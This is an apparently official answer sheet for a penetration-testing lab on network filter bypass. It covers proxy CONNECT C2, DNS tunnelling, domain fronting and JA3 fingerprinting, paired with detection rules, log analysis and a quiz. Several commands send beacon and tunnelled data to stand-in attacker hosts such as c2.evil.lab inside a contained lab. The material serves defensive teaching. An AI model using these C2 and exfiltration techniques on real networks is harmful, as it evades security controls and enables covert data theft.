# Answers: Bypassing Network Filters

Course: PEN-300, Module 08 · Worked solutions for the lab. Command output below is **illustrative** —
timestamps, byte counts, cipher names and Squid cache codes will differ on your run and across image
versions. What matters is the *shape* of each result and the detection logic. All commands run from
the `lab/` directory; client commands go through `docker compose exec client python /opt/client/beacon.py`.

Setup assumed complete: `./scripts/gen-lab-cert.sh`, `docker compose pull`, `docker compose up -d`.

---

## Exercise 1 — Prove the perimeter and the sanctioned paths

```
$ docker compose exec client python /opt/client/beacon.py direct
[*] trying DIRECT TCP to attacker 172.29.0.20:443 (should fail - no route)...
[+] blocked as expected: [Errno 113] No route to host        # or a timeout

$ docker compose exec client python /opt/client/beacon.py web --host allowed-cdn.lab
[*] GET http://allowed-cdn.lab/task via proxy -> HTTP/1.1 200 OK

$ docker compose exec client python /opt/client/beacon.py web --host c2.evil.lab
[*] GET http://c2.evil.lab/task via proxy -> HTTP/1.1 403 Forbidden

$ docker compose exec -T proxy cat /var/log/squid/access.log
1699... 172.28.0.10 TCP_MISS/200   74 GET http://allowed-cdn.lab/task host=allowed-cdn.lab
1699... 172.28.0.10 TCP_DENIED/403 ... GET http://c2.evil.lab/task  host=c2.evil.lab
```

**Reasoning.** `direct` fails because the client is only on the `corp` network and the attacker only
on `inet`; they share no L2/L3 path, so there is genuinely no route — this is the honest model of a
default-deny perimeter firewall, enforced by Docker network segmentation rather than by trusting a
rule. The proxy then enforces the *web policy*: `allowed-cdn.lab` is on the `dstdomain` allowlist (200),
`c2.evil.lab` is not (`TCP_DENIED/403`). Two different controls, two different layers.

**Dead end worth knowing.** If `direct` *succeeds*, your containers ended up on a shared network — check
`docker network inspect <project>_corp` and confirm the attacker is **not** attached, and that both
networks are `internal: true`.

---

## Exercise 2 — Detect allowlist violations

```
$ docker compose exec client python /opt/client/beacon.py web --host c2.evil.lab
$ docker compose exec client python /opt/client/beacon.py web --host malware.test
$ docker compose exec -T proxy cat /var/log/squid/access.log > access.log
$ python3 scripts/analyze-proxy-log.py access.log
[i] parsed 5 proxy requests

[1] ALLOWLIST VIOLATIONS (denied egress): 2
    - 172.28.0.10 GET http://c2.evil.lab/task (TCP_DENIED/403)
    - 172.28.0.10 GET http://malware.test/task (TCP_DENIED/403)
...
```

**Reasoning.** Every attempt to reach a non-sanctioned host is refused *and recorded* at the one place
all web egress must pass. The rule is "alert on any request the allowlist denied." On a bare proxy
`TCP_DENIED/403` is the tell; a category-filtering proxy would log the blocked category instead.

**False positive to baseline.** Legitimate but un-allowlisted destinations (a new SaaS vendor, OCSP/CRL
endpoints, software-update hosts) produce the same denial. The rule finds *policy gaps*, not malice by
itself — pair it with reputation/newly-seen-domain context.

---

## Exercise 3 — Proxy-aware HTTPS C2 over a CONNECT tunnel

```
$ docker compose exec client python /opt/client/beacon.py https --host allowed-cdn.lab
[*] HTTPS C2 via CONNECT allowed-cdn.lab:443 -> CONNECT ok (HTTP/1.1 200 Connection established); TLS=TLSv1.3/TLS_AES_256_GCM_SHA384
    body: b'TASK: PING\n'

$ docker compose exec client python /opt/client/beacon.py https --host c2.evil.lab
[*] HTTPS C2 via CONNECT c2.evil.lab:443 -> proxy refused CONNECT: HTTP/1.1 403 Forbidden

$ docker compose exec -T proxy cat /var/log/squid/access.log
1699... 172.28.0.10 TCP_TUNNEL/200 870 CONNECT allowed-cdn.lab:443 host=allowed-cdn.lab
1699... 172.28.0.10 TCP_DENIED/403   0 CONNECT c2.evil.lab:443   host=c2.evil.lab
```

**Reasoning.** For HTTPS the client asks the proxy to `CONNECT host:443`; the proxy decides purely on
the host, then blind-relays encrypted bytes. To the allowlisted front the tunnel completes and real C2
flows inside — but the proxy log shows only host, status and byte counts (`TCP_TUNNEL/200`), never the
`TASK: PING` body. To `c2.evil.lab` the CONNECT is denied before any TLS. This is the crux of HTTPS C2:
the proxy's only lever is the host, which motivates both domain fronting (Ex. 6) and JA3 (Ex. 7).

**Dead end.** A TLS error instead of a body usually means the cert step was skipped — re-run
`./scripts/gen-lab-cert.sh` and `docker compose up -d` so the HTTPS listener starts (see
`docker compose logs attacker`).

---

## Exercise 4 — DNS tunnelling

```
$ docker compose exec client python /opt/client/beacon.py dns --data HELLO-LAB --count 20
[*] DNS A 48454c4c4f2d4c41422d3030302e742e6576696c2e6c6162... -> answered (49 bytes, rcode=0)
...
$ docker compose exec client python /opt/client/beacon.py dns --data HELLO-LAB --type TXT --count 5

$ docker compose logs attacker | grep dns
[..] [dns] query type=1 name=48454c...742e6576696c2e6c6162 decoded='HELLO-LAB-000' from 172.29.0.3
[..] [dns] query type=16 name=... decoded='HELLO-LAB-000' from 172.29.0.3
...
$ docker compose logs resolver | tail
[INFO] 172.28.0.10:5xxxx - 4660 "A IN 48454c...742e6576696c2e6c6162. udp 64 false 512" NOERROR ...
```

**Reasoning.** The client never connects to the attacker. It sends DNS queries to the **resolver**
(172.28.0.3); the resolver is authoritative-forwarding `t.evil.lab` to the attacker (172.29.0.20),
which decodes the hex in the leftmost label back to the benign payload. The attacker log shows the
source as `172.29.0.3` — the *resolver*, confirming the resolver is the unwitting relay. That is why
DNS tunnelling beats the firewall: only sanctioned DNS egress ever crosses the boundary.

**Dead end.** `SERVFAIL`/`rcode=2` means the resolver could not reach the upstream — check the attacker
container is up and listening on 53 (`docker compose logs attacker`), and that the `t.evil.lab` block
in the Corefile points at `172.29.0.20:53`.

---

## Exercise 5 — DNS-tunnelling detection (volume + entropy)

```
$ docker compose logs --no-color resolver > dns.log
$ python3 scripts/analyze-dns-log.py dns.log
[i] parsed 25 DNS queries across 2 zone(s)

  zone=evil.lab         queries=  25 unique_subdomains=  25 mean_label_entropy=3.86 types=[A:20,TXT:5]  <== TUNNEL SUSPECTED
  zone=example.test     queries=   3 unique_subdomains=   2 mean_label_entropy=1.58 types=[A:3]

[!] 1 zone(s) look like a DNS channel: evil.lab
    Detection rule: alert when a single zone exceeds a unique-subdomain volume
    threshold with mean leftmost-label entropy above a bound.
```

**Reasoning.** The tunnel produces many *unique* subdomains under one zone, each a high-entropy hex
blob (~3.8 bits/char), nothing like the handful of low-entropy, cache-friendly names (`www`, `api`)
normal resolution produces (~1–2 bits/char). The detector keys on exactly that: unique-subdomain
*volume* AND mean label *entropy* per zone. Raw query count alone is a poor signal (busy hosts and
CDNs are noisy); the entropy+uniqueness combination separates a channel from browsing.

**False positive to baseline.** Some legitimate services use high-entropy, per-request subdomains (CDN
edge tokens, antivirus/telemetry lookups, some CAPTCHA/anti-bot). Baseline those zones per environment
or the rule will fire on them. Over DoH/DoT the queries would not even reach this plaintext resolver —
which is why blocking/forcing DoH through the resolver matters.

---

## Exercise 6 — Domain fronting

```
$ docker compose exec client python /opt/client/beacon.py front --host allowed-cdn.lab --inner c2.evil.lab
[*] FRONT: route=allowed-cdn.lab  inner Host=c2.evil.lab -> HTTP/1.1 200 OK
    (proxy allowed the front; attacker acted on the inner Host - check attacker log)

$ docker compose logs attacker | grep c2.evil.lab
[..] [c2-http] GET /task Host=c2.evil.lab from 172.29.0.2        # proxy's inet IP

$ python3 scripts/analyze-proxy-log.py access.log
...
[2] DOMAIN FRONTING (route host != inner Host header): 1
    - 172.28.0.10 routed to allowed-cdn.lab but Host: c2.evil.lab  <= FRONTED
```

**Reasoning.** Squid applies the `dstdomain` allowlist to the **routing** host in the request-target
(`allowed-cdn.lab`, allowed), while the attacker application keys off the **inner `Host` header**
(`c2.evil.lab`). The routing name and the application name disagree — the essence of fronting. In this
plaintext case both appear in the proxy log, so the analytic catches the mismatch.

**The honest limit.** For real HTTPS fronting the inner `Host` is *inside TLS*, so it never appears in
the `CONNECT` log — the proxy sees only the allowlisted front. Catching that needs **TLS inspection**
(terminate TLS, read the decrypted `Host`, compare to SNI) or **JA3**/threat-intel on the front. This
lab reproduces the detectable plaintext form and reasons about the encrypted one; it does not MITM TLS.

**Dead end.** If the mismatch does not appear, confirm Squid forwarded your `Host` header rather than
rewriting it — check the `host=` field in the raw log line; the beacon sets `Host: c2.evil.lab`
explicitly on the fronted request.

---

## Exercise 7 — JA3 fingerprint

```
# terminal A: find the corp bridge and capture
$ docker network ls | grep corp            # -> <project>_corp, note the NETWORK ID
$ ip -o link | grep br-<id12>              # the bridge interface name
$ sudo tcpdump -i br-xxxxxxxxxxxx -w hello.pcap 'tcp port 443'

# terminal B: generate a handshake
$ docker compose exec client python /opt/client/beacon.py https --host allowed-cdn.lab

# stop tcpdump, then:
$ python3 scripts/ja3_from_clienthello.py hello.pcap
JA3 string: 771,4866-4867-4865-...,0-11-10-35-16-...,29-23-30-25-24,0-1-2
JA3 MD5   : 3b5074b1b5d032e5620f69f9f700 ...
Detection rule: compare this fingerprint against a browser baseline / known-bad list; ...
```

**Reasoning.** JA3 hashes the ClientHello's version, cipher list, extension list, supported groups and
EC point formats — fields whose *ordering* is characteristic of the client's TLS library. Here the
client is Python's `ssl`/OpenSSL, so you get a stable Python-OpenSSL JA3, visibly different from a
Chrome/Firefox JA3. A blue team keeps allow/deny lists of JA3s: a flow claiming to be a browser but
carrying a Python/C2-toolkit JA3 is suspicious even though the body is encrypted. JA3 is the
fingerprinting half of TLS inspection; it needs no decryption, only the cleartext ClientHello.

**If you cannot capture on the bridge** (rootless Docker, macOS/Windows Docker Desktop where the bridge
is inside a VM): that is a real limitation — say so. You can still run the script against any sample
ClientHello to see the field extraction, and reason about how the fingerprint would be compared. The
*concept* (client-stack fingerprint, independent of destination) is the deliverable, not a specific
hash.

**Caveats to record.** JA3 is not identity: shared libraries collide (many apps on the same OpenSSL
share a JA3), and adversaries randomise/grease fingerprints. Treat it as a strong corroborator, and
note JA4 as the modern, more robust successor.

---

## Exercise 8 — Capstone matrix (model answer)

| Technique (MITRE) | Artefact | Data source (this lab) | Detection rule | Reproduced here? | Known false positive |
|-------------------|----------|------------------------|----------------|------------------|----------------------|
| Egress over allowed port (T1071) | No route / flow bypassing proxy; "443" without TLS | Segmentation result; firewall/flow logs | Alert on permitted-port egress not via proxy/resolver; port≠protocol on 443 | Partly (direct blocked by segmentation; flow-log rule reasoned) | App with a hard-coded proxy; health probes |
| Proxy-aware / CONNECT C2 (T1071.001, T1572) | `CONNECT` to rare/non-allowlisted host; beacon cadence | Squid access log (`analyze-proxy-log.py`) | Alert on denied/rare CONNECT hosts; near-constant inter-request intervals | Yes | OCSP/CRL, update agents, Slack-style pollers |
| DNS tunnelling (T1071.004, T1572, T1048) | Many unique high-entropy subdomains in one zone | CoreDNS query log (`analyze-dns-log.py`) | Alert on per-zone unique-subdomain volume + mean label entropy | Yes | CDN edge tokens, AV/telemetry lookups |
| HTTPS C2 (T1071.001) | Beacon metadata; non-browser/C2 JA3; cert/SNI oddities | Proxy log + JA3 (`ja3_from_clienthello.py`) | Regular-interval CONNECT beacons; JA3 on known-bad / not-a-browser | Partly (metadata + JA3 yes; body needs TLS inspection — reasoned) | Fixed-poll apps; shared-library JA3 collisions |
| Domain fronting (T1090.004) | Routing host ≠ application host | Proxy log (plaintext) / TLS inspection (encrypted) | Alert on request-target ≠ `Host`; under inspection SNI ≠ decrypted `Host` | Partly (plaintext yes; encrypted SNI/Host mismatch reasoned) | Legit CDN/virtual-host; API gateways |

**Hardening, ranked (what each actually stops):**
1. **Default-deny egress + allowlist** — removes the free lanes; forces all web through the proxy and
   all DNS through the resolver (modelled by the segmentation here).
2. **Mandatory logged allowlisting proxy** — gives allowlist-violation and beaconing detection even for
   encrypted C2 (metadata is always logged).
3. **Resolver monitoring + DNS controls** — catches tunnelling via the volume/entropy anomaly; blocks
   endpoint DoH/DoT bypass.
4. **TLS inspection where feasible, JA3/JA4 everywhere** — restores body/`Host` visibility (kills
   fronting) or fingerprints the client stack when you cannot decrypt.
5. **NSM (Zeek/Suricata)** — validates 443 is really TLS and corroborates when a single chokepoint is
   bypassed.

A complete answer marks the three "Partly" rows as reasoned (not reproduced) and states, for each,
exactly what this local lab cannot do (no TLS MITM, no real CDN, lab-scale thresholds).

---

## Self-check quiz

1. Why does the client's `direct` connection to the attacker fail, and what real control does that
   model?
2. For an HTTPS `CONNECT` tunnel, name two things the proxy *can* log and two it *cannot* see.
3. In DNS tunnelling, which component actually carries the data across the perimeter, and why does
   that make the attack hard to block without breaking name resolution?
4. The DNS detector keys on two properties per zone. What are they, and why is raw query count a poor
   signal on its own?
5. In domain fronting, which name does the filter see and which name does the server act on? Why is the
   mismatch invisible in the log for the HTTPS case but visible for the plaintext case?
6. What does a JA3 fingerprint identify — a destination, a user, or a client TLS stack? Give one reason
   it is a corroborator rather than proof.
7. Which single control most directly removes the "egress over an allowed port" bypass, and why?
8. Map each lab technique to its primary MITRE ATT&CK ID.
9. Name two parts of real-world filter bypass this lab models but does not fully reproduce, and why.
10. A proxy allowlist denial fires for a legitimate new SaaS vendor. Is the detection wrong? How do you
    tune it?

### Answers

1. The client (corp net) and attacker (inet net) share no network, so there is no route — modelling a
   default-deny **perimeter firewall**: only the proxy (80/443) and resolver (53) bridge the two.
2. **Can log:** the `CONNECT` host, port, status, byte counts, timing (and client). **Cannot see:** the
   TLS-encrypted body and the inner HTTP `Host` header (without SSL inspection).
3. The **internal recursive resolver** forwards the attacker's zone and thus carries the encoded labels
   out; blocking it wholesale breaks DNS for everyone, so defenders must *monitor* rather than simply
   deny.
4. **Unique-subdomain volume** and **mean leftmost-label entropy** per zone. Raw count is noisy (busy
   hosts, CDNs), whereas many unique high-entropy labels in one zone is a channel-specific signature.
5. The filter sees the **routing** name (request-target/SNI, e.g. the allowlisted front); the server
   acts on the **application** name (inner `Host`, the real C2). In HTTPS the inner `Host` is encrypted
   so only SNI shows in the log; in plaintext both appear, so the mismatch is directly loggable.
6. A **client TLS stack** (the library/tool), independent of destination or cert. It is a corroborator
   because shared libraries collide (many apps → one JA3) and fingerprints can be randomised/greased.
7. **Default-deny egress with allowlisting** (forcing all traffic through the sanctioned proxy/resolver)
   — it removes the open 80/443/53 lanes that the technique relies on.
8. Allowed-port egress → T1071; proxy/CONNECT C2 → T1071.001 + T1572; DNS tunnelling → T1071.004 +
   T1572 (+ T1048 for exfil); HTTPS C2 → T1071.001; domain fronting → T1090.004.
9. Examples: **real TLS MITM/SSL-bump** (so encrypted body and inner-`Host` fronting are reasoned, not
   seen) and **real CDN domain fronting** (modelled with a local front; major CDNs disabled the classic
   form). Also production-scale thresholds and carrier DNS. Honesty about these is part of the report.
10. Not wrong — the rule correctly flags a **policy gap**, not malice. Tune by allowlisting the vetted
    vendor and adding context (newly-seen-domain, reputation) so genuine new-but-benign destinations are
    triaged rather than treated as C2.
